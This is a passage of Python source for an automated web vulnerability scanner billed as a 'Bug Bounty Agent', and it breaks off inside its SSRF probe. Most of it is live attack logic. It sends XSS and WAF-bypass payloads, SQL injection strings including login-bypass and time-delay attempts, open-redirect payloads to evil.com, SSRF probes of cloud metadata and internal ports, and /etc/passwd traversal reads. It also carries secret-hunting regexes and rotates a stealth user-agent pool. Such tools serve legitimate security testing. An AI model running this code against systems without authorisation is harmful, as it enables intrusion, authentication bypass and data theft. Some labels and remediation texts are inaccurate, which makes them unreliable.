"""
Bug Bounty Agent - Intelligent Bug Hunter
Self-studying vulnerability scanner that learns from responses and adapts.
Finds REAL bugs: XSS, SQLi, Open Redirect, SSRF, IDOR, CORS, info disclosure.

ONLY use on authorized targets (HackerOne/Bugcrowd programs).
"""

import sys as _sys
import os as _os
# Force UTF-8 everywhere on Windows to prevent encoding crashes
_os.environ.setdefault("PYTHONIOENCODING", "utf-8")
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    # Use ProactorEventLoop on Windows for SSL support (default in Python 3.14)
    import asyncio as _asyncio
    try:
        _asyncio.set_event_loop_policy(_asyncio.WindowsProactorEventLoopPolicy())
    except Exception:
        pass

import asyncio
import logging
import random
import re
import json
import urllib.parse
from datetime import datetime
from pathlib import Path
from typing import Optional, Dict
from dataclasses import dataclass, field
from pathlib import Path

import httpx
from jinja2 import Template

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT
from modules.stealth import USER_AGENTS_POOL

logger = logging.getLogger(__name__)


def _rand_ua() -> str:
    """Return a random User-Agent from the stealth pool."""
    return random.choice(USER_AGENTS_POOL)


# ─────────────────────────────────────────
# KNOWLEDGE GRAPH -- the agent's brain
# ─────────────────────────────────────────

@dataclass
class TargetKnowledge:
    """Everything the agent learns about a target as it scans."""
    domain: str
    base_url: str = ""                                    # http or https base
    endpoints: list = field(default_factory=list)        # discovered URLs
    parameters: list = field(default_factory=list)        # URL params found
    forms: list = field(default_factory=list)              # form actions + fields
    reflected_params: list = field(default_factory=list)   # params that echo input
    technologies: list = field(default_factory=list)       # detected tech
    waf_detected: str = ""                                 # WAF name if any
    waf_bypasses: list = field(default_factory=list)       # payloads that got through
    waf_xss_bypasses: list = field(default_factory=list)   # WAF-specific XSS bypasses
    waf_sqli_bypasses: list = field(default_factory=list)  # WAF-specific SQLi bypasses
    interesting_headers: dict = field(default_factory=dict) # unusual response headers
    js_files: list = field(default_factory=list)           # JavaScript file URLs
    api_endpoints: list = field(default_factory=list)      # API routes found
    error_patterns: list = field(default_factory=list)     # error messages found
    findings: list = field(default_factory=list)           # confirmed vulns
    attempts: int = 0                                      # total requests made
    insights: list = field(default_factory=list)           # learnings for chaining

    def add_insight(self, text: str):
        if text not in self.insights:
            self.insights.append(text)

    def has_finding(self, vuln_type: str, location: str) -> bool:
        return any(f["type"] == vuln_type and f["location"] == location for f in self.findings)

    def add_finding(self, vuln_type: str, severity: str, location: str, evidence: str, payload: str = "", remediation: str = ""):
        if not self.has_finding(vuln_type, location):
            self.findings.append({
                "type": vuln_type,
                "severity": severity,
                "location": location,
                "evidence": evidence,
                "payload": payload,
                "remediation": remediation,
            })


# ─────────────────────────────────────────
# PAYLOAD DATABASES
# ─────────────────────────────────────────

XSS_PAYLOADS = [
    # Basic
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "'-alert(1)-'",
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    # Attribute escape
    '" onmouseover="alert(1)',
    "' onmouseover='alert(1)",
    '" onfocus="alert(1)" autofocus="',
    # WAF bypass
    '<scr<script>ipt>alert(1)</scr</script>ipt>',
    '<svg/onload=alert(1)>',
    '<img src=x onerror=prompt(1)>',
    '<<script>alert(1)//',
    '<body onload=alert(1)>',
    '<input onfocus=alert(1) autofocus>',
    # Encoding bypasses
    '<script>alert(String.fromCharCode(88,83,83))</script>',
    'javascript:alert(1)',
    '<a href="javascript:alert(1)">click</a>',
    # Polyglot
    'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e',
    # Template injection
    '{{7*7}}',
    '${7*7}',
    '#{7*7}',
]

SQLI_PAYLOADS = [
    # Error-based
    "'",
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' #",
    "1' ORDER BY 1--",
    "1' ORDER BY 100--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "1; WAITFOR DELAY '0:0:5'--",
    # Boolean-based
    "' AND '1'='1",
    "' AND '1'='2",
    "1 AND 1=1",
    "1 AND 1=2",
    # Time-based (careful)
    "' OR SLEEP(3)--",
    "1; SELECT SLEEP(3)",
    # NoSQL
    '{"$gt":""}',
    '{"$ne":""}',
]

SQLI_ERROR_PATTERNS = [
    r"sql syntax",
    r"mysql_fetch",
    r"mysql_num_rows",
    r"ORA-\d{5}",
    r"PostgreSQL.*ERROR",
    r"Warning.*mysql_",
    r"Microsoft.*ODBC",
    r"Microsoft.*SQL.*Server",
    r"SQLite.*error",
    r"pg_query",
    r"pg_exec",
    r"syntax error at or near",
    r"Unclosed quotation mark",
    r"SQLSTATE\[",
    r"PDOException",
    r"unterminated quoted string",
    r"quoted string not properly terminated",
]

REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "/\\evil.com",
    "https:evil.com",
    "////evil.com",
    "https://evil.com%2f%2f",
    "/.evil.com",
    "https://evil.com@legitimate.com",
    "https://legitimate.com.evil.com",
    "%0d%0aLocation:%20https://evil.com",
]

REDIRECT_PARAMS = ["url", "redirect", "redirect_url", "redirect_uri", "return", "return_url",
                    "returnTo", "next", "target", "dest", "destination", "redir", "goto",
                    "out", "view", "login?to", "continue", "callback", "path", "forward"]

SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://0.0.0.0",
    "http://[::1]",
    "http://169.254.169.254/latest/meta-data/",  # AWS metadata
    "http://metadata.google.internal/",            # GCP metadata
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:6379",
    "http://0177.0.0.1",                          # Octal bypass
    "http://2130706433",                           # Decimal bypass
]

SSRF_PARAMS = ["url", "uri", "path", "src", "source", "href", "link", "image",
               "image_url", "img", "file", "page", "document", "folder", "feed",
               "host", "port", "to", "out", "dir", "load", "fetch", "proxy"]

SENSITIVE_PATTERNS = {
    "AWS Key": r'AKIA[0-9A-Z]{16}',
    "AWS Secret": r'(?i)aws(.{0,20})?(?-i)[\'"][0-9a-zA-Z\/+]{40}[\'"]',
    "Google API Key": r'AIza[0-9A-Za-z\\-_]{35}',
    "Firebase": r'(?i)firebase[a-z0-9_.-]+\.firebaseio\.com',
    "Slack Token": r'xox[baprs]-[0-9a-zA-Z]{10,}',
    "GitHub Token": r'gh[pousr]_[A-Za-z0-9_]{36,}',
    "JWT Token": r'eyJ[A-Za-z0-9-_]+\.eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_.+/=]+',
    "Private Key": r'-----BEGIN (RSA |EC |DSA )?PRIVATE KEY-----',
    "Basic Auth": r'(?i)basic\s+[a-zA-Z0-9+/=]{20,}',
    "Bearer Token": r'(?i)bearer\s+[a-zA-Z0-9_.~+/=-]{20,}',
    "Stripe Key": r'sk_live_[0-9a-zA-Z]{24,}',
    "Mailgun": r'key-[0-9a-zA-Z]{32}',
    "Twilio": r'SK[0-9a-fA-F]{32}',
    "SendGrid": r'SG\.[0-9A-Za-z\-_]{22}\.[0-9A-Za-z\-_]{43}',
    "Heroku API": r'[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}',
    "Password in URL": r'(?i)(password|passwd|pwd|secret)\s*[=:]\s*[^\s&]{3,}',
    "Internal IP": r'(?:10|172\.(?:1[6-9]|2\d|3[01])|192\.168)\.\d{1,3}\.\d{1,3}',
    "Email Address": r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}',
}

INFO_DISCLOSURE_PATHS = [
    "/.env", "/.git/config", "/.git/HEAD", "/.svn/entries",
    "/.DS_Store", "/wp-config.php.bak", "/config.php.bak",
    "/backup.sql", "/database.sql", "/dump.sql",
    "/phpinfo.php", "/info.php", "/test.php",
    "/server-status", "/server-info",
    "/.htaccess", "/.htpasswd",
    "/api/swagger.json", "/api/docs", "/swagger-ui.html",
    "/graphql", "/graphiql",
    "/debug", "/debug/vars", "/debug/pprof",
    "/_debug", "/__debug__",
    "/trace", "/actuator", "/actuator/env", "/actuator/health",
    "/elmah.axd", "/el.aspx",
    "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/robots.txt", "/sitemap.xml",
    "/.well-known/security.txt",
    "/package.json", "/composer.json",
    "/Dockerfile", "/docker-compose.yml",
    "/.dockerenv",
    "/wp-json/wp/v2/users",
    "/api/v1/", "/api/v2/",
    "/admin", "/admin/", "/administrator",
    "/login", "/signin", "/auth",
    "/register", "/signup",
    "/forgot-password", "/reset-password",
]


# ─────────────────────────────────────────
# PHASE 1: DISCOVERY -- map the attack surface
# ─────────────────────────────────────────

async def discover_endpoints(domain: str, knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Crawl the target to find endpoints, parameters, and JS files."""
    # Try HTTPS first, fall back to HTTP
    base_url = f"https://{domain}"
    try:
        test = await client.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"
        try:
            test = await client.get(base_url, timeout=5)
        except Exception:
            knowledge.add_insight(f"Could not connect to {domain} on HTTPS or HTTP")
            return

    knowledge.base_url = base_url
    visited = set()
    to_visit = [base_url, f"{base_url}/", f"{base_url}/robots.txt", f"{base_url}/sitemap.xml"]

    sem = asyncio.Semaphore(MAX_CONCURRENT)

    async def fetch_page(url: str):
        if url in visited or len(visited) > 20:  # Cap at 20 pages to prevent connection pool exhaustion
            return
        visited.add(url)
        knowledge.attempts += 1

        async with sem:
            try:
                resp = await client.get(url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                body = resp.content.decode('utf-8', errors='replace')

                # Extract links
                links = re.findall(r'(?:href|src|action)=["\']([^"\']+)["\']', body, re.I)
                for link in links:
                    full = urllib.parse.urljoin(url, link)
                    parsed = urllib.parse.urlparse(full)

                    if domain in parsed.netloc:
                        if full not in visited and len(visited) < 50:
                            to_visit.append(full)

                        # Track endpoints
                        clean_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                        if clean_url not in knowledge.endpoints:
                            knowledge.endpoints.append(clean_url)

                        # Track parameters
                        if parsed.query:
                            params = urllib.parse.parse_qs(parsed.query)
                            for param in params:
                                entry = {"url": clean_url, "param": param, "sample_value": params[param][0]}
                                if not any(p["url"] == clean_url and p["param"] == param for p in knowledge.parameters):
                                    knowledge.parameters.append(entry)

                # Extract JS files
                js_files = re.findall(r'(?:src)=["\']([^"\']*\.js(?:\?[^"\']*)?)["\']', body, re.I)
                for js in js_files:
                    full_js = urllib.parse.urljoin(url, js)
                    if full_js not in knowledge.js_files:
                        knowledge.js_files.append(full_js)

                # Extract form actions and fields
                forms = re.findall(r'<form[^>]*action=["\']([^"\']*)["\'][^>]*>(.*?)</form>', body, re.I | re.S)
                for action, form_body in forms:
                    inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', form_body, re.I)
                    full_action = urllib.parse.urljoin(url, action)
                    knowledge.forms.append({"action": full_action, "fields": inputs, "page": url})

                # Extract API endpoints from JS
                api_patterns = re.findall(r'["\']/(api/[^"\']+)["\']', body, re.I)
                for api in api_patterns:
                    full_api = f"{base_url}/{api}"
                    if full_api not in knowledge.api_endpoints:
                        knowledge.api_endpoints.append(full_api)

                # Check response headers for interesting stuff
                for header, value in resp.headers.items():
                    hl = header.lower()
                    if hl in ("server", "x-powered-by", "x-aspnet-version", "x-debug", "x-runtime"):
                        knowledge.interesting_headers[header] = value

                # Detect WAF
                waf_signatures = {
                    "cloudflare": "Cloudflare",
                    "akamai": "Akamai",
                    "sucuri": "Sucuri",
                    "incapsula": "Imperva/Incapsula",
                    "aws": "AWS WAF",
                    "mod_security": "ModSecurity",
                    "wordfence": "Wordfence",
                }
                server = resp.headers.get("server", "").lower()
                for sig, name in waf_signatures.items():
                    if sig in server or sig in str(resp.headers).lower():
                        knowledge.waf_detected = name
                        knowledge.add_insight(f"WAF detected: {name}. Will need bypass techniques.")

            except Exception as e:
                logger.debug(f"Discovery failed for {url}: {e}")

    # Crawl
    while to_visit and len(visited) < 50:
        batch = to_visit[:10]
        to_visit = to_visit[10:]
        await asyncio.gather(*[fetch_page(url) for url in batch])

    knowledge.add_insight(f"Discovered {len(knowledge.endpoints)} endpoints, {len(knowledge.parameters)} params, {len(knowledge.js_files)} JS files")


# ─────────────────────────────────────────
# PHASE 2: PROBE -- test for real vulns
# ─────────────────────────────────────────

async def probe_xss(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test for reflected XSS on discovered parameters."""
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    # First: find which params reflect input
    canary = "mia7x7test"

    async def test_reflection(param_info: dict):
        async with sem:
            url = param_info["url"]
            param = param_info.get("param", param_info.get("name", "q"))
            try:
                test_url = f"{url}?{param}={canary}"
                resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1

                if canary in resp.content.decode('utf-8', errors='replace'):
                    knowledge.reflected_params.append(param_info)
                    knowledge.add_insight(f"Parameter '{param}' at {url} reflects input -- XSS candidate")
            except BaseException:
                pass

    # Test all params for reflection
    await asyncio.gather(*[test_reflection(p) for p in knowledge.parameters[:30]])

    # Now test reflected params with actual XSS payloads
    async def test_xss(param_info: dict, payload: str):
        async with sem:
            url = param_info["url"]
            param = param_info.get("param", param_info.get("name", "q"))
            try:
                encoded = urllib.parse.quote(payload, safe='')
                test_url = f"{url}?{param}={encoded}"
                resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1

                # Check if payload appears unescaped in response
                if payload in resp.content.decode('utf-8', errors='replace') or payload.replace('"', '&quot;') not in resp.content.decode('utf-8', errors='replace') and '<script>' in payload and '<script>' in resp.content.decode('utf-8', errors='replace'):
                    # Verify it's actually in HTML context (not JSON or something)
                    ct = resp.headers.get("content-type", "")
                    if "html" in ct:
                        knowledge.add_finding(
                            "Reflected XSS",
                            "high",
                            f"{url}?{param}=",
                            f"Payload reflected unescaped in HTML response",
                            payload,
                            f"Sanitize the '{param}' parameter. Use output encoding. Implement Content-Security-Policy header.",
                        )
                        if knowledge.waf_detected:
                            knowledge.waf_bypasses.append(payload)
                            knowledge.add_insight(f"XSS payload bypassed {knowledge.waf_detected} WAF")
                        return True

                # Check for template injection
                if '{{7*7}}' in payload and '49' in resp.content.decode('utf-8', errors='replace'):
                    knowledge.add_finding(
                        "Server-Side Template Injection",
                        "critical",
                        f"{url}?{param}=",
                        "Template expression {{7*7}} evaluated to 49",
                        payload,
                        "Never pass user input directly into template engines. Use sandboxed templates.",
                    )
                    return True

                if '${7*7}' in payload and '49' in resp.content.decode('utf-8', errors='replace'):
                    knowledge.add_finding(
                        "Expression Language Injection",
                        "critical",
                        f"{url}?{param}=",
                        "Expression ${7*7} evaluated to 49",
                        payload,
                        "Disable EL evaluation on user input. Use parameterized queries.",
                    )
                    return True

            except BaseException:
                pass
            return False

    # Use WAF-specific bypasses first if available, then standard payloads
    xss_payloads = knowledge.waf_xss_bypasses + XSS_PAYLOADS if knowledge.waf_xss_bypasses else XSS_PAYLOADS

    for param_info in knowledge.reflected_params:
        for payload in xss_payloads:
            found = await test_xss(param_info, payload)
            if found:
                break  # One confirmed XSS per param is enough


async def probe_sqli(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test for SQL injection on discovered parameters."""
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    async def test_sqli(param_info: dict, payload: str):
        async with sem:
            url = param_info["url"]
            param = param_info.get("param", param_info.get("name", "q"))
            try:
                # GET test
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1
                body = resp.content.decode('utf-8', errors='replace')

                # Check for SQL error patterns
                for pattern in SQLI_ERROR_PATTERNS:
                    match = re.search(pattern, body, re.I)
                    if match:
                        knowledge.add_finding(
                            "SQL Injection (Error-based)",
                            "critical",
                            f"{url}?{param}=",
                            f"SQL error triggered: '{match.group()}'",
                            payload,
                            f"Use parameterized queries. Never concatenate user input into SQL. Use an ORM.",
                        )
                        knowledge.add_insight(f"SQLi confirmed at {param}. DB type likely: {_guess_db(match.group())}")
                        return True

            except BaseException:
                pass
            return False

    # Boolean-based detection: compare responses
    async def test_boolean_sqli(param_info: dict):
        async with sem:
            url = param_info["url"]
            param = param_info.get("param", param_info.get("name", "q"))
            original_value = param_info.get("sample_value", "1")
            try:
                # True condition
                true_url = f"{url}?{param}={original_value}' AND '1'='1"
                true_resp = await client.get(true_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1

                # False condition
                false_url = f"{url}?{param}={original_value}' AND '1'='2"
                false_resp = await client.get(false_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1

                # If responses differ significantly, might be boolean SQLi
                if abs(len(true_resp.content.decode('utf-8', errors='replace')) - len(false_resp.content.decode('utf-8', errors='replace'))) > 50 and true_resp.status_code == false_resp.status_code:
                    knowledge.add_finding(
                        "SQL Injection (Boolean-based)",
                        "critical",
                        f"{url}?{param}=",
                        f"Response differs between TRUE and FALSE conditions (size diff: {abs(len(true_resp.content.decode('utf-8', errors='replace')) - len(false_resp.content.decode('utf-8', errors='replace')))} bytes)",
                        f"TRUE: {original_value}' AND '1'='1 | FALSE: {original_value}' AND '1'='2",
                        "Use parameterized queries. Implement input validation.",
                    )
                    return True

            except BaseException:
                pass
            return False

    # Use WAF-specific bypasses first if available, then standard payloads
    sqli_payloads = (knowledge.waf_sqli_bypasses + SQLI_PAYLOADS[:8]) if knowledge.waf_sqli_bypasses else SQLI_PAYLOADS[:8]

    for param_info in knowledge.parameters[:20]:
        for payload in sqli_payloads:
            found = await test_sqli(param_info, payload)
            if found:
                break

        # Also try boolean-based
        await test_boolean_sqli(param_info)

    # POST form testing -- this catches login form SQLi, search forms, etc.
    async def test_form_sqli(form: dict, payload: str):
        async with sem:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                return False
            try:
                for target_field in fields:
                    # Build form data with payload in one field at a time
                    data = {}
                    for f in fields:
                        if f == target_field:
                            data[f] = payload
                        else:
                            data[f] = "test"

                    resp = await client.post(
                        action,
                        data=data,
                        timeout=REQUEST_TIMEOUT,
                        follow_redirects=True,
                        headers={"User-Agent": _rand_ua()},
                    )
                    knowledge.attempts += 1
                    body = resp.content.decode('utf-8', errors='replace')

                    for pattern in SQLI_ERROR_PATTERNS:
                        match = re.search(pattern, body, re.I)
                        if match:
                            knowledge.add_finding(
                                "SQL Injection (Error-based)",
                                "critical",
                                f"POST {action} [field: {target_field}]",
                                f"SQL error triggered in POST form: '{match.group()}'",
                                payload,
                                f"Use parameterized queries on the '{target_field}' field. Never concatenate user input into SQL.",
                            )
                            knowledge.add_insight(f"POST SQLi confirmed in form field '{target_field}' at {action}")
                            return True

            except BaseException:
                pass
            return False

    # Test XSS in POST forms too
    async def test_form_xss(form: dict, payload: str):
        async with sem:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                return False
            try:
                for target_field in fields:
                    data = {}
                    for f in fields:
                        if f == target_field:
                            data[f] = payload
                        else:
                            data[f] = "test"

                    resp = await client.post(
                        action,
                        data=data,
                        timeout=REQUEST_TIMEOUT,
                        follow_redirects=True,
                        headers={"User-Agent": _rand_ua()},
                    )
                    knowledge.attempts += 1

                    if payload in resp.content.decode('utf-8', errors='replace'):
                        ct = resp.headers.get("content-type", "")
                        if "html" in ct:
                            knowledge.add_finding(
                                "Reflected XSS (POST)",
                                "high",
                                f"POST {action} [field: {target_field}]",
                                f"POST form field '{target_field}' reflects payload unescaped in HTML",
                                payload,
                                f"Sanitize the '{target_field}' field. Use output encoding.",
                            )
                            return True

            except BaseException:
                pass
            return False

    for form in knowledge.forms[:10]:
        # Test SQLi on forms
        for payload in SQLI_PAYLOADS[:6]:
            found = await test_form_sqli(form, payload)
            if found:
                break

        # Test XSS on forms
        for payload in XSS_PAYLOADS[:5]:
            found = await test_form_xss(form, payload)
            if found:
                break

    # Boolean-based POST SQLi (response diffing on forms)
    async def test_form_boolean_sqli(form: dict):
        async with sem:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                return False
            try:
                for target_field in fields:
                    # Baseline: normal value
                    base_data = {f: "test" for f in fields}
                    base_resp = await client.post(action, data=base_data, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                    knowledge.attempts += 1
                    base_len = len(base_resp.content.decode('utf-8', errors='replace'))

                    # True condition
                    true_data = {f: "test" for f in fields}
                    true_data[target_field] = "' OR '1'='1"
                    true_resp = await client.post(action, data=true_data, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                    knowledge.attempts += 1

                    # False condition
                    false_data = {f: "test" for f in fields}
                    false_data[target_field] = "' OR '1'='2"
                    false_resp = await client.post(action, data=false_data, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                    knowledge.attempts += 1

                    true_len = len(true_resp.content.decode('utf-8', errors='replace'))
                    false_len = len(false_resp.content.decode('utf-8', errors='replace'))

                    # If TRUE and FALSE produce different responses, SQLi likely
                    if abs(true_len - false_len) > 50:
                        knowledge.add_finding(
                            "SQL Injection (Boolean-based POST)",
                            "critical",
                            f"POST {action} [field: {target_field}]",
                            f"TRUE vs FALSE response diff: {abs(true_len - false_len)} bytes. TRUE={true_len}B, FALSE={false_len}B, Baseline={base_len}B",
                            f"TRUE: ' OR '1'='1 | FALSE: ' OR '1'='2",
                            f"Use parameterized queries on '{target_field}'. Never concatenate user input into SQL.",
                        )
                        knowledge.add_insight(f"Boolean POST SQLi found in '{target_field}' at {action} via response diffing")
                        return True

                    # Also check: TRUE response differs from baseline (login bypass)
                    if abs(true_len - base_len) > 200 and true_resp.status_code == 200:
                        # Check if TRUE actually logged us in
                        true_body = true_resp.content.decode('utf-8', errors='replace').lower()
                        if any(w in true_body for w in ["welcome", "dashboard", "logout", "account", "profile", "sign out"]):
                            knowledge.add_finding(
                                "SQL Injection (Authentication Bypass)",
                                "critical",
                                f"POST {action} [field: {target_field}]",
                                f"SQL injection bypasses authentication. ' OR '1'='1 grants access. Response changed from {base_len}B to {true_len}B with auth indicators.",
                                "' OR '1'='1",
                                f"Use parameterized queries. Implement proper authentication.",
                            )
                            knowledge.add_insight(f"AUTH BYPASS via SQLi in '{target_field}' -- critical finding")
                            return True

            except BaseException:
                pass
            return False

    for form in knowledge.forms[:10]:
        await test_form_boolean_sqli(form)


async def probe_csrf(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test for Cross-Site Request Forgery on forms."""
    if not knowledge.forms:
        return
    for form in knowledge.forms[:15]:
        action = form.get("action", "")
        fields = form.get("fields", [])
        page = form.get("page", "")

        if not action or not fields:
            continue

        # Skip login/search forms -- CSRF on those is usually not impactful
        action_lower = action.lower()
        if any(skip in action_lower for skip in ["/login", "/signin", "/search", "/logout"]):
            continue

        # Check if form has a CSRF token
        csrf_field_names = ["csrf", "csrftoken", "csrf_token", "_token", "authenticity_token",
                            "xsrf", "xsrf_token", "__requestverificationtoken", "antiforgery",
                            "csrfmiddlewaretoken", "_csrf"]

        has_csrf = any(
            any(csrf in f.lower() for csrf in csrf_field_names)
            for f in fields
        )

        if not has_csrf:
            # Also check for CSRF in cookies
            # No token in form AND action does something (POST endpoint)
            knowledge.add_finding(
                "Cross-Site Request Forgery (CSRF)",
                "medium",
                f"POST {action}",
                f"Form at {page} has no CSRF token. Fields: {', '.join(fields[:5])}. An attacker can forge requests on behalf of authenticated users.",
                f"Form fields: {', '.join(fields)}",
                "Add a CSRF token to all state-changing forms. Use SameSite cookie attribute.",
            )


async def probe_path_traversal(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test for path traversal / local file inclusion."""
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    # Target params that look like file paths
    file_params = ["file", "path", "page", "doc", "document", "folder", "dir",
                   "include", "require", "load", "template", "tpl", "view", "content"]

    traversal_payloads = [
        ("../../../etc/passwd", ["root:", "/bin/bash", "/bin/sh"]),
        ("....//....//....//etc/passwd", ["root:", "/bin/bash"]),
        ("..\\..\\..\\windows\\win.ini", ["[fonts]", "[extensions]"]),
        ("..%2f..%2f..%2fetc%2fpasswd", ["root:"]),
        ("php://filter/convert.base64-encode/resource=index", []),
        ("/etc/passwd", ["root:", "/bin/bash"]),
    ]

    targets = []
    for param_info in knowledge.parameters:
        if param_info.get("param", param_info.get("name", "q")).lower() in file_params:
            targets.append(param_info)

    # Also test all params with file-like values
    for param_info in knowledge.parameters:
        val = param_info.get("sample_value", "")
        if any(ext in val.lower() for ext in [".htm", ".php", ".jsp", ".asp", ".txt", ".xml", ".html"]):
            if param_info not in targets:
                targets.append(param_info)

    async def test_traversal(param_info: dict, payload: str, indicators: list):
        async with sem:
            url = param_info["url"]
            param = param_info.get("param", param_info.get("name", "q"))
            try:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1
                body = resp.content.decode('utf-8', errors='replace')

                # Check for file content indicators
                if indicators:
                    for indicator in indicators:
                        if indicator in body:
                            knowledge.add_finding(
                                "Path Traversal / Local File Inclusion",
                                "critical",
                                f"{url}?{param}=",
                                f"File content found in response. Indicator: '{indicator}'",
                                payload,
                                f"Never use user input in file paths. Use a whitelist of allowed files.",
                            )
                            knowledge.add_insight(f"LFI confirmed at {param} -- can read server files")
                            return True
                else:
                    # For php://filter, check for base64 output
                    if "php://filter" in payload and len(body) > 100:
                        import base64
                        try:
                            decoded = base64.b64decode(body.strip())
                            if len(decoded) > 10:
                                knowledge.add_finding(
                                    "Local File Inclusion (PHP filter)",
                                    "critical",
                                    f"{url}?{param}=",
                                    f"php://filter wrapper works. Can read source code via base64 encoding.",
                                    payload,
                                    "Disable PHP wrappers. Don't use include() with user input.",
                                )
                                return True
                        except Exception:
                            pass
            except BaseException:
                pass
            return False

    for target in targets[:10]:
        for payload, indicators in traversal_payloads:
            found = await test_traversal(target, payload, indicators)
            if found:
                break

    # Also test forms with file-like parameters
    for form in knowledge.forms[:5]:
        fields = form.get("fields", [])
        action = form.get("action", "")
        for field in fields:
            if field.lower() in file_params:
                try:
                    for payload, indicators in traversal_payloads[:3]:
                        data = {f: "test" for f in fields}
                        data[field] = payload
                        resp = await client.post(action, data=data, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                        knowledge.attempts += 1
                        for indicator in indicators:
                            if indicator in resp.content.decode('utf-8', errors='replace'):
                                knowledge.add_finding(
                                    "Path Traversal (POST)",
                                    "critical",
                                    f"POST {action} [field: {field}]",
                                    f"File content in POST response. Indicator: '{indicator}'",
                                    payload,
                                    f"Never use user input in file paths.",
                                )
                                break
                except Exception:
                    pass


async def probe_open_redirect(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test for open redirect vulnerabilities."""
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    # Check known redirect parameter names in discovered params
    redirect_targets = []
    for param_info in knowledge.parameters:
        if param_info.get("param", param_info.get("name", "q")).lower() in REDIRECT_PARAMS:
            redirect_targets.append(param_info)

    # Also check common redirect endpoints
    base_urls = list(set(p["url"] for p in knowledge.parameters[:5]))
    for base in base_urls:
        for rp in REDIRECT_PARAMS[:8]:
            redirect_targets.append({"url": base, "param": rp, "sample_value": ""})

    async def test_redirect(param_info: dict, payload: str):
        async with sem:
            url = param_info["url"]
            param = param_info.get("param", param_info.get("name", "q"))
            try:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=False)
                knowledge.attempts += 1

                # Check if it redirects to our evil domain
                location = resp.headers.get("location", "")
                if "evil.com" in location:
                    knowledge.add_finding(
                        "Open Redirect",
                        "medium",
                        f"{url}?{param}=",
                        f"Redirects to attacker-controlled URL. Location header: {location}",
                        payload,
                        f"Validate redirect URLs against a whitelist. Don't allow user-controlled redirect targets.",
                    )
                    return True

            except BaseException:
                pass
            return False

    for target in redirect_targets[:15]:
        for payload in REDIRECT_PAYLOADS[:5]:
            found = await test_redirect(target, payload)
            if found:
                break


async def probe_ssrf(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test for SSRF by injecting internal URLs into URL-like parameters."""
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    ssrf_targets = []
    for param_info in knowledge.parameters:
        if param_info.get("param", param_info.get("name", "q")).lower() in SSRF_PARAMS:
            ssrf_targets.append(param_info)

    async def test_ssrf(param_info: dict, payload: str):
        async with sem:
            url = param_info["url"]
            param = param_info.get("param", param_info.get("name", "q"))
            try:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                resp = await client.get(test_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1

                body = resp.content.decode('utf-8', errors='replace').lower()
                # Signs of SSRF: internal service responses
                ssrf_indicators = [
                    "root:", "/bin/bash",                    # /etc/passwd
                    "ami-id", "instance-id", "instance-type", # AWS metadata
                    "computeMetadata",                        # GCP metadata
                    "openssh", "ssh-",                        # SSH banner
                    "mysql", "mariadb",                       # DB banner
                    "redis_version",                          # Redis
                    "220 ",                                   # FTP/SMTP banner
                ]

                for indicator in ssrf_indicators:
                    if indicator in body:
                        knowledge.add_finding(
                            "Server-Side Request Forgery (SSRF)",
                            "critical",
                            f"{url}?{param}=",
